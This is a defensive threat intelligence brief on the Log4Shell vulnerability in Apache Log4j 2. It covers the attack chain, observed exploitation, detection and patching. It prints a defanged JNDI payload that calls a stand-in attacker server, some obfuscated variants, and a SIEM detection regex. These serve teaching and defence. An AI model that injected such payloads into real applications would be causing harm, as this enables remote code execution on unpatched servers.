# Threat Intelligence Report: Log4Shell (CVE-2021-44228)

A threat intelligence brief written from the point of view of a SOC analyst. It
explains what Log4Shell is, how it works, who used it, how to detect it, and how
to fix it. Every fact is sourced from primary references, listed at the end.

- Report ID: TI-2026-0001
- Author: Orlando Del Valle Sanchez
- Date: 2026-12-02
- Classification: TLP:CLEAR (public information)
- Subject: CVE-2021-44228, "Log4Shell", Apache Log4j 2

---

## 1. Executive summary

Log4Shell is a remote code execution (RCE) flaw in Apache Log4j 2, a Java
logging library used in a huge number of applications. An attacker who gets a
target to log a short, crafted string can make the server run code of the
attacker's choice, with no login and no user action. It is rated the maximum
severity, CVSS 10.0.

It matters to any analyst because Log4j is almost everywhere, the attack is easy
to launch, and the crafted string often lands in normal fields like a username,
a User-Agent header, or a search box. CISA lists it as a Known Exploited
Vulnerability with known ransomware use. It was disclosed on December 10, 2021,
and remains exploited today against systems that were never patched.

- Severity: Critical. CVSS 3.1 base score 10.0.
- Impact: Full remote code execution and system takeover.
- Status: Actively exploited. On the CISA KEV list since disclosure.

## 2. Vulnerability details

| Field | Value |
|---|---|
| CVE | CVE-2021-44228 |
| Common name | Log4Shell |
| Product | Apache Log4j 2 (Java logging library) |
| Affected versions | 2.0-beta9 through 2.14.1 (RCE) |
| CVSS 3.1 score | 10.0 (Critical) |
| CVSS vector | AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H |
| Weakness | CWE-20, CWE-400, CWE-502 |
| Disclosed | December 10, 2021 |
| Exploitation observed | On or around December 1, 2021 |
| CISA KEV | Added 2021-12-10, remediation due 2021-12-24 |
| Known ransomware use | Yes (per CISA KEV) |

The CVSS vector in plain words: attackable over the network (AV:N), easy to do
(AC:L), needs no privileges (PR:N) and no user interaction (UI:N), can break out
of its scope (S:C), and fully breaks confidentiality, integrity, and
availability (C:H/I:H/A:H). That is why the score is a perfect 10.

## 3. How the attack works

Log4j has a feature that expands special strings inside log messages. One of
these is a JNDI lookup. JNDI (Java Naming and Directory Interface) can fetch an
object from a remote server over LDAP, RMI, or DNS.

The problem: affected versions expand these lookups even when the string came
from an attacker. So if an application logs attacker-controlled text, the
attacker can smuggle in a JNDI lookup.

The classic payload looks like this (defanged for safety):

```
${jndi:ldap://attacker-server[.]com/a}
```

Attack chain, step by step:

1. The attacker sends the string in any field the app logs: a username, a
   `User-Agent` header, a search box, a form field.
2. The vulnerable Log4j sees `${jndi:ldap://...}` and treats it as a lookup.
3. The server reaches out to the attacker's LDAP server.
4. The attacker's server replies with a malicious Java class.
5. The server loads and runs that class. The attacker now has code execution.

The key danger is step 1. The attacker does not need access. They just need
their text to be written to a log somewhere, which is extremely common.

## 4. Observed use

- Mass internet scanning for the vulnerability began within days of disclosure.
- The FBI observed exploitation to deploy cryptomining and botnet malware.
- Threat actors used it to drop ransomware (CISA marks known ransomware use).
- Attackers quickly obfuscated the payload to dodge simple filters, for example
  `${${lower:j}ndi:...}` and many nested-lookup variants.

## 5. Indicators and detection

Detection focuses on the payload string and the callback traffic. Note that
blocking attacker IPs is unreliable, because scanning volume from researchers is
huge; CISA advises focusing on signs of successful exploitation, not scans.

What to hunt for:

- Log entries or HTTP fields containing `${jndi:` in any form, including
  obfuscated variants like `${${lower:j}ndi:` or `${env:...:-j}ndi`.
- Outbound LDAP (389), LDAPS (636), or RMI (1099) connections from servers that
  should not make them, especially from Java application servers.
- Outbound DNS from an app server to an unusual external domain, which can be
  the first callback even when LDAP is blocked.
- A Java process (`java`) spawning unexpected child processes like `curl`,
  `wget`, `/bin/sh`, or `powershell`.
- Configuration changes on Log4j assets since December 1, 2021, which could mean
  an attacker patched the host to keep control.

Example detection idea for a SIEM:

```
Alert when a web request field or log line matches the regex:
  \$\{(\$\{[^}]*\}|[^}])*jndi:   (case-insensitive)
Then correlate with any outbound LDAP/RMI/DNS from the same host.
```

## 6. MITRE ATT&CK mapping

- T1190 Exploit Public-Facing Application: the initial RCE via the logged string.
- T1105 Ingress Tool Transfer: the server pulls the malicious class from the
  attacker's server.
- T1059 Command and Scripting Interpreter: code runs after the class loads.
- T1496 Resource Hijacking: common follow-on, cryptomining.
- Impact: ransomware deployment in some campaigns.

## 7. Remediation

Primary fix, in order of preference:

1. Upgrade Log4j to a fixed version.
   - Java 8 or later: Log4j 2.17.0 or newer.
   - Java 7: Log4j 2.12.3. (Java 7 is end of life; move to Java 8.)
   - Note: patching Java is not enough. You must upgrade the Log4j library.
2. If you cannot upgrade right away, remove the `JndiLookup.class` from the
   classpath as a temporary workaround.
3. Block outbound LDAP, RMI, and DNS from servers that do not need them, or
   allowlist only known-good destinations.

Later Log4j issues (CVE-2021-45046, CVE-2021-45105, CVE-2021-44832) mean the
safest target is the latest 2.17.x or newer. Upgrading to 2.17.1 clears all four.

Response actions for a SOC:

- Treat any asset that used a vulnerable Log4j as suspect and hunt for
  compromise, not just patch it.
- Keep a record of what was patched and when, to detect an attacker who patched
  the host to hide.
- Report confirmed compromises to CISA and the FBI.

## 8. Analyst takeaways

- The lesson is supply-chain risk. The flaw was in a tiny logging library buried
  inside thousands of products, so most victims did not know they ran Log4j.
- Input ends up in logs. "It is only a log message" is false. Logged data is
  still processed, so it is still an attack surface.
- Detection beats IP blocking here. The signal is the payload string and the
  outbound callback, not the source address.

## 9. References

1. NVD. CVE-2021-44228 Detail. https://nvd.nist.gov/vuln/detail/CVE-2021-44228
2. CISA, FBI, NSA, and partners. Joint Cybersecurity Advisory AA21-356A,
   "Mitigating Log4Shell and Other Log4j-Related Vulnerabilities."
   https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-356a
3. CISA Known Exploited Vulnerabilities Catalog (entry for CVE-2021-44228).
   https://www.cisa.gov/known-exploited-vulnerabilities-catalog
4. Apache Log4j Security Vulnerabilities.
   https://logging.apache.org/log4j/2.x/security.html
